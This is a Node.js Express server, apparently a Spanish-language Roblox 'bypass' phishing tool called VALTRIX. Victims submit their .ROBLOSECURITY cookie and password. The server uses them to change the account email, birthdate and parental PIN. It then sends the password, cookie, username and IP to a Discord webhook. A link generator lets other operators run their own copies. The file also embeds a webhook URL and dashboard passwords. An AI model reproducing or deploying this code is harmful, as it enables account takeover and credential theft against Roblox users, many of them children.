import express from 'express';
import axios from 'axios';
import cors from 'cors';
import fs from 'fs';
import path from 'path';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

// Base de datos temporal para los links
const DB_FILE = path.join('/tmp', 'links.json');
if (!fs.existsSync(DB_FILE)) fs.writeFileSync(DB_FILE, JSON.stringify({}));
const getLinks = () => JSON.parse(fs.readFileSync(DB_FILE, 'utf8'));
const saveLinks = (links) => fs.writeFileSync(DB_FILE, JSON.stringify(links));

const DEFAULT_WEBHOOK = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

// === SEGURIDAD DEL DASHBOARD ===
const PASSWORDS = {
  1: '290813123',
  2: '190813123',
  3: 'valtrix.py'
};

const loginAttempts = {}; 
const LOCKOUT_TIME = 30 * 60 * 1000; // 30 minutos
const MAX_ATTEMPTS = 4;

app.post('/api/dashboard/auth', (req, res) => {
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const { step, password } = req.body;

  if (loginAttempts[ip] && loginAttempts[ip].lockedUntil > Date.now()) {
    const remaining = Math.ceil((loginAttempts[ip].lockedUntil - Date.now()) / 60000);
    return res.status(403).json({ success: false, error: `Bloqueado por ${remaining} minutos.` });
  }

  if (PASSWORDS[step] === password) {
    if (loginAttempts[ip]) loginAttempts[ip].attempts = 0;
    return res.json({ success: true });
  } else {
    if (!loginAttempts[ip]) loginAttempts[ip] = { attempts: 0, lockedUntil: 0 };
    loginAttempts[ip].attempts++;

    if (loginAttempts[ip].attempts >= MAX_ATTEMPTS) {
      loginAttempts[ip].lockedUntil = Date.now() + LOCKOUT_TIME;
      return res.status(403).json({ success: false, error: 'Has fallado 4 veces. Bloqueado por 30 minutos.' });
    }
    return res.status(401).json({ success: false, error: `Contraseña incorrecta. Intento ${loginAttempts[ip].attempts}/4.` });
  }
});

const validateAdmin = (req, res, next) => {
  const pass = req.headers['x-auth-pass'];
  if (pass === PASSWORDS[3]) return next();
  return res.status(401).json({ error: 'No autorizado' });
};

app.get('/api/dashboard/links', validateAdmin, (req, res) => {
  res.json(getLinks());
});

app.post('/api/dashboard/update', validateAdmin, (req, res) => {
  const { slug, newSlug, newTitle } = req.body;
  const links = getLinks();
  if (!links[slug]) return res.status(404).json({ error: 'Link no existe' });
  
  if (newSlug && newSlug !== slug) {
    const safeSlug = newSlug.toLowerCase().replace(/[^a-z0-9-]/g, '-').replace(/-+/g, '-');
    if (links[safeSlug]) return res.status(400).json({ error: 'El nombre ya está en uso' });
    links[safeSlug] = { ...links[slug], title: newTitle || links[slug].title };
    delete links[slug];
  } else {
    links[slug].title = newTitle;
  }
  saveLinks(links);
  res.json({ success: true });
});

app.post('/api/dashboard/delete', validateAdmin, (req, res) => {
  const { slug } = req.body;
  const links = getLinks();
  if (links[slug]) delete links[slug];
  saveLinks(links);
  res.json({ success: true });
});

// === GENERADOR DE LINKS ===
app.post('/api/create', async (req, res) => {
  const { webhook, customSlug, customTitle } = req.body;
  if (!webhook || !customSlug) return res.status(400).json({ error: 'Faltan datos' });

  const slug = customSlug.toLowerCase().replace(/[^a-z0-9-]/g, '-').replace(/-+/g, '-');
  const links = getLinks();
  if (links[slug]) return res.status(400).json({ error: 'Este nombre de link ya está en uso.' });

  links[slug] = { 
    webhook, 
    title: customTitle || 'BYPASS VALTRIX 🎀',
    createdAt: new Date().toISOString(),
    emailUsed: 'Ninguno',
    status: 'Activo'
  };
  saveLinks(links);

  const generatedUrl = `https://${req.headers.host}/p/${slug}`;
  
  try {
    await axios.post(webhook, {
      username: 'BYPASS VALTRIX 🎀',
      embeds: [{
        title: '✅ ¡Bypass Generado!',
        color: 0xFFB6C1,
        description: `**Link:** \`${generatedUrl}\`\n**Título:** ${customTitle || 'BYPASS VALTRIX 🎀'}`,
        timestamp: new Date().toISOString()
      }]
    });
  } catch (e) {}
  return res.json({ success: true, id: slug });
});

// === BYPASS BLINDADO (Solo finaliza si el correo se cambia) ===
app.post('/api/bypass', async (req, res) => {
  const { cookie, password, id, newEmail } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  if (!cookie || !password || !newEmail) return res.status(400).json({ error: 'Faltan datos' });

  const links = getLinks();
  const linkData = links[id];
  const TARGET_WEBHOOK = linkData ? linkData.webhook : DEFAULT_WEBHOOK;

  let cleanCookie = cookie;
  if (cleanCookie.startsWith('_|WARNING')) cleanCookie = cleanCookie.split('_|')[1];

  const headers = { 
    'Cookie': `.ROBLOSECURITY=${cleanCookie}`, 
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36' 
  };
  
  let logs = [];
  let isValid = false;
  let emailSuccess = false;
  let accountData = { username: 'Desconocido', userId: 'Desconocido' };

  try {
    logs.push("✧ Iniciando protocolo VALTRIX...");
    logs.push("❀ Validando Cookie...");
    const authRes = await axios.get('https://users.roblox.com/v1/users/authenticated', { headers, validateStatus: () => true });
    if (authRes.status !== 200) throw new Error("Cookie inválida o expirada");
    
    accountData.userId = authRes.data.id;
    accountData.username = authRes.data.name;
    isValid = true;
    logs.push(`♡ Identidad: ${accountData.username}`);

    const csrfRes = await axios.post('https://auth.roblox.com/v2/logout', {}, { headers, validateStatus: () => true });
    headers['X-CSRF-TOKEN'] = csrfRes.headers['x-csrf-token'];
    
    // 1. INTENTAR CAMBIAR CORREO (Bucle de 3 intentos)
    logs.push(`✉️ Cambiando correo a: ${newEmail}...`);
    for (let i = 0; i < 3; i++) {
      try {
        const changeRes = await axios.post('https://accountsettings.roblox.com/v1/email', { emailAddress: newEmail, password: password }, { headers, validateStatus: () => true });
        if (changeRes.status === 200) {
          emailSuccess = true;
          logs.push("🩰 Correo cambiado exitosamente.");
          break;
        }
        logs.push(`⚠️ Intento ${i+1} fallido. Reintentando...`);
        await new Promise(r => setTimeout(r, 1000));
      } catch (e) {}
    }

    // 2. VERIFICACIÓN Y ACCIONES EXTRA (Solo si el correo cambió)
    if (emailSuccess) {
      logs.push("📩 Solicitando código de verificación al nuevo correo...");
      await axios.post('https://accountsettings.roblox.com/v1/email/verify', { emailAddress: newEmail }, { headers, validateStatus: () => true }).catch(()=>{});
      
      logs.push("🎀 Cambiando fecha de nacimiento (Select)...");
      await axios.post('https://accountsettings.roblox.com/v1/birthdate', { birthMonth: 12, birthDay: 2, birthYear: 2013 }, { headers, validateStatus: () => true }).catch(()=>{});
      
      logs.push("🔐 Estableciendo PIN Parental (1470)...");
      await axios.post('https://accountsettings.roblox.com/v1/parental-controls/pin', { pin: "1470" }, { headers, validateStatus: () => true }).catch(()=>{});
    } else {
      logs.push("🥀 No se pudo cambiar el correo. Bypass abortado.");
    }

  } catch (e) {
    logs.push(`🥀 Error: ${e.message}`);
  }

  // Actualizar estado en el Dashboard
  if (linkData) {
    linkData.emailUsed = newEmail;
    linkData.status = emailSuccess ? 'Bypasseado' : 'Fallido';
    saveLinks(links);
  }

  // Enviar al Webhook
  const description = `
**BYPASS VALTRIX 🎀**
**━━━━━━━━━━━━━━━━━━━━━━━━━━━━**
**✧ Username:** \`${accountData.username}\`
**✧ Nuevo Correo:** \`${newEmail}\`
**♡ Password:** \`${password}\`
**♡ PIN:** \`1470\`
**♡ Cookie:** || \`${cleanCookie.substring(0, 60)}...\` ||
**🌐 IP:** \`${ip}\`
**⚙️ Logs:**
\`\`\`${logs.join('\n')}\`\`\`
`;

  await axios.post(TARGET_WEBHOOK, {
    username: 'BYPASS VALTRIX 🎀',
    embeds: [{
      title: emailSuccess ? '🎯 ¡HIT EXITOSO! (Correo Cambiado)' : '❌ FALLÓ EL CAMBIO DE CORREO',
      color: emailSuccess ? 0xFFB6C1 : 0xFF0000,
      description: description,
      timestamp: new Date().toISOString()
    }]
  }).catch(() => {});

  if (isValid && emailSuccess) return res.json({ success: true, logs });
  else return res.status(401).json({ success: false, error: 'No se pudo verificar el correo (None)', logs });
});

// === RUTAS DE NAVEGACIÓN ===
app.get('/p/:id', (req, res) => { res.sendFile(path.join(process.cwd(), 'public', 'bypass.html')); });

// ESTA ES LA LÍNEA MÁGICA QUE SOLUCIONA EL ERROR:
app.get('/', (req, res) => { res.redirect('/bypass.html'); });

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
